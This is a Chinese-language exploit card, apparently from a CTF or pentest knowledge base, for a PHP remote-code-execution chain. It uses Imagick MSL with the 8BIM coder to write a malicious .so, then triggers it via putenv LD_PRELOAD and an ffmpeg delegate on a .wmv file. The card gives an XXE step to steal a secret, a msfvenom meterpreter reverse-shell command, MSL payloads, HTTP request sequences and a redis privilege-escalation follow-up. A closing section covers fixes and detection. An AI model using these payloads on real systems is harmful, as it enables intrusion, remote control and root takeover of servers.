---
id: web-php-rce-imagick-wmv-ffmpeg-delegate-ldpreload
title: PHP putenv(LD_PRELOAD) 借 ImageMagick 处理 wmv 调起的 ffmpeg 子进程加载恶意 .so：MSL 8BIM 写入 + 任意对象实例化触发
type: scenario
domain: web
path: web/php/rce
technique: imagick-wmv-ffmpeg-delegate-ldpreload-so-load
tags:
- php
- rce
- ld-preload
- putenv
- imagick
- imagemagick
- msl
- ffmpeg
- delegate
- file-write
- 8bim
- object-instantiation
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1163
  verified_at: '2026-12-13T14:27:43+08:00'
  notes: 已对照原文与6张截图核对：8BIM 写 so、vid:msl 上传临时文件、wmv 触发 ffmpeg delegate 继承 LD_PRELOAD、msf 上线与 redis 提权链条一致；无比赛名与 source 字段
url: /docs/web/php/rce/web-php-rce-imagick-wmv-ffmpeg-delegate-ldpreload/
draft: false
kb_aliases:
- LD_PRELOAD 劫持 ffmpeg
- ImageMagick delegate LD_PRELOAD
- wmv 触发 ffmpeg 加载 so
- 8BIM 写 .so
- Imagick 写共享库
- putenv LD_PRELOAD 无 system 触发
- ffmpeg 预加载劫持
---

## 一句话结论

当 PHP 页面存在用户可控的 `putenv("LD_PRELOAD=/tmp/<so>.so")` 与任意对象实例化（`new ReflectionClass($_GET['byte'])->newInstanceArgs($_GET['ctf'])`）时，可先用 `Imagick` 的 MSL（经 `vid:msl:/tmp/php*` 命中上传临时文件）把恶意 ELF 共享库以 `8BIM` coder 写到 `/tmp/2.so`，再在同一请求里让 `LD_PRELOAD` 指向它并实例化 `Imagick` 读取 `.wmv` 文件——ImageMagick 处理 wmv 会调用外部 `ffmpeg`，子进程继承环境变量后由动态链接器加载该 .so，构造函数在 `main` 之前执行，完成不依赖 `system()` 的 RCE。

## 原理

- **LD_PRELOAD 只影响子进程**：`putenv()` 修改当前 PHP 进程的环境变量，PHP 自身不会重新加载库；但此后任何 fork/exec 出的子进程都会继承 `LD_PRELOAD`，glibc 动态链接器在启动时按路径加载共享库并执行其 `__attribute__((constructor))`。本例的 exec 触发点不是 `system()`，而是 ImageMagick 自己。
- **ImageMagick 的 delegate 子进程**：加载冷门格式（如 `wmv`）时 ImageMagick 通过 delegates 调起外部 `ffmpeg` 处理。`Imagick::__construct('/tmp/ss.wmv')` 一执行，ffmpeg 子进程启动并继承父进程的 `LD_PRELOAD`，恶意 .so 被加载。
- **写入精确的 .so**：页面没有上传接口，但 `ReflectionClass` 任意实例化可变出 `Imagick`；MSL 脚本 `<read filename="inline:data:text/8BIM;base64,<ELF 的 base64>"/><write filename="8BIM:/tmp/2.so"/>` 用 `8BIM` coder 把构造参数里的 ELF 字节以资源块形式落盘为 `/tmp/2.so`，不经过会改写数据的图片编码器。MSL 本身经 `ctf[]=vid:msl:/tmp/php*` 引入：`vid:` coder 用掩码展开 `/tmp/php*`，命中 PHP 对 multipart 上传自动落盘的临时文件，其内容就是攻击者提交的 MSL。
- **两个前置原语的拼合**：`putenv` 分支要求 `is_numeric($_GET['so']) && $_GET['key'] === $secret`，`key` 可先用同页 `SimpleXMLElement` 的 XXE（`dataIsURL=true` 加载攻击者 DTD，`php://filter/convert.base64-encode` 外带 `config.php`）读出；随后一次请求同时带 `so=2&key=...&byte=Imagick&ctf[]=/tmp/ss.wmv`，先设置环境变量再实例化 Imagick，命中 wmv→ffmpeg 的 delegate。
- **为什么不用 system 触发**：目标常把 `system/exec/mail` 等禁用或收窄；ImageMagick 的 delegate 调用是图片处理链自带的 exec，属于另一条环境变量注入的生效路径。原文用 msf 生成的 ELF-so 回连成功（正向马不通、改公网 msf 上线）。

## 触发条件

- PHP 代码存在可控的 `putenv("LD_PRELOAD=/tmp/".$_GET['so'].".so")`（或等价地把用户输入拼进环境变量）且必要的鉴权值可获取（本例经 XXE 读 config.php 得到 secret）。
- 存在任意对象实例化入口（`ReflectionClass::newInstanceArgs` / `new $class(...)`），可实例化内置类 `Imagick`。
- ImageMagick 安装了 ffmpeg delegate 且允许处理 `wmv` 等冷门 coder（`policy.xml` 未禁用）；PHP 为 glibc 动态链接的非 setuid 环境。
- `/tmp` 可写且路径可预测；攻击者能把 MSL 送入 ImageMagick（本例 `vid:msl:/tmp/php*` 命 multipart 上传临时文件）。
- 恶意 .so 大小受写入通道限制（inline base64 + MSL），原文用 msfvenom 生成 `linux/x64/meterpreter/reverse_tcp` 的 ELF-so。

## 利用步骤

1. 先用同页 `SimpleXMLElement` XXE 读 `config.php` 拿到 `$secret`（`?byte=SimpleXMLElement&ctf[]=http://vps/harder.xml&ctf[]=2&ctf[]=true`）。
2. `msfvenom -p linux/x64/meterpreter/reverse_tcp lhost=<ip> lport=<port> -f elf-so > 3.so`，base64 编码。
3. 发送 multipart 请求：URL 带 `?byte=Imagick&ctf[]=vid:msl:/tmp/php*`，文件部分内容为 MSL：`<read filename="inline:data:text/8BIM;base64,<3.so base64>"/><write filename="8BIM:/tmp/2.so"/>`，把恶意共享库写到 `/tmp/2.so`。
4. 再用第二条 MSL（同样 `vid:msl:/tmp/php*`）写出一个 `/tmp/ss.wmv`（内容只需能被识别为 wmv 触发 ffmpeg；原文用 `inline:data://image/x-portable-anymap` 的 PPM 附带序列化数据）。
5. 请求 `/?byte=Imagick&ctf[]=/tmp/ss.wmv&so=2&key=<secret>`：先 `putenv(LD_PRELOAD=/tmp/2.so)`，再实例化 Imagick 读取 wmv，ffmpeg 子进程加载 .so，msf 上线。
6. 上线后做信息收集/提权（原文在容器内找到 `/etc/redis6.0/redis.conf` 的 redis 密码，再用 `module load` 加载恶意模块提权 root）。

## PoC

写 .so 的 MSL（multipart 文件内容，boundary 任意）：

```xml
<?xml version="1.0" encoding="UTF-8"?>
<image>
  <read filename="inline:data:text/8BIM;base64,<ELF-SO-BASE64>" />
  <write filename="8BIM:/tmp/2.so" />
</image>
```

写触发用 wmv 的 MSL：

```xml
<?xml version="1.0" encoding="UTF-8"?>
<image>
 <read filename="inline:data://image/x-portable-anymap;base64,UDYKOSA5CjI1NQpBQUFB...==" />
 <write filename="/tmp/ss.wmv" />
</image>
```

请求序列：

```http
POST /?byte=Imagick&ctf[]=vid:msl:/tmp/php* HTTP/1.1
Content-Type: multipart/form-data; boundary=----X

------X
Content-Disposition: form-data; name="exec"; filename="exec.msl"

<image><read filename="inline:data:text/8BIM;base64,<SO>"/><write filename="8BIM:/tmp/2.so"/></image>
------X--
```

```http
GET /?byte=Imagick&ctf[]=/tmp/ss.wmv&so=2&key=<secret> HTTP/1.1
```

说明：`so` 只允许数字（`is_numeric`），因此 .so 文件名要落在 `/tmp/<数字>.so`；`8BIM` coder 用于二进制保真写入，原文实测回连成功。

## 变体与关联

- **同 vid/msl 通道写 webshell**：`[[web-php-rce-imagick-vid-msl-upload-temp-file-webshell]]` 用同一「上传临时文件 + vid 通配」手法执行 MSL，但目标是写 PHP webshell；本卡的差异是 8BIM 写二进制 .so + ImageMagick delegate 作为 LD_PRELOAD 的 exec 触发点。
- **常规 LD_PRELOAD 触发**：`[[web-php-rce-source-putenv-ldpreload-upload-jpg-so]]`（源码 putenv + `system()` 触发 + 上传 .so 改 jpg）、`[[web-php-rce-putenv-fixed-filename-write-ldpreload-wget]]`（任意 putenv + 固定文件名写 + `wget` 子进程触发）；本卡不需要页面存在任何 system/exec 调用，exec 由图片处理链提供。
- **同页前置原语**：`SimpleXMLElement` XXE 读配置见 `[[web-php-native-class-simplexml-xxe-datalisurl]]`；任意类实例化见 `[[web-php-reflectionclass-newinstanceargs-imagick-msl-webshell]]`。
- **后续提权**：容器内 redis 密码泄露 + `module load` 提权见 `[[pentest-privilege-escalation-redis-module-load-root-exec]]`。

## 检测与防御

- **修复**：禁止把用户输入拼入 `putenv()`（不放过任何环境变量改写入口）；禁止对用户输入使用 `ReflectionClass`/动态 new，确需动态构造时做类名与参数白名单；`policy.xml` 禁用 MSL/VID 与不必要的 delegate（特别是 ffmpeg）。
- **系统层**：`disable_functions` 关闭 `putenv` 及 exec 族；Web 进程与 `/tmp` 隔离（per-user tmp、noexec）；容器最小权限、只读根文件系统。
- **检测**：请求中出现 `vid:msl:`、`msl:`、`inline:data:text/8BIM`、`8BIM:` 写入；`/tmp` 出现 ELF 共享库文件且被 ffmpeg 进程映射（`/proc/<pid>/maps` 含 /tmp/*.so）；`putenv` 参数含 `LD_PRELOAD`；ImageMagick 进程产生异常 ffmpeg 子进程。
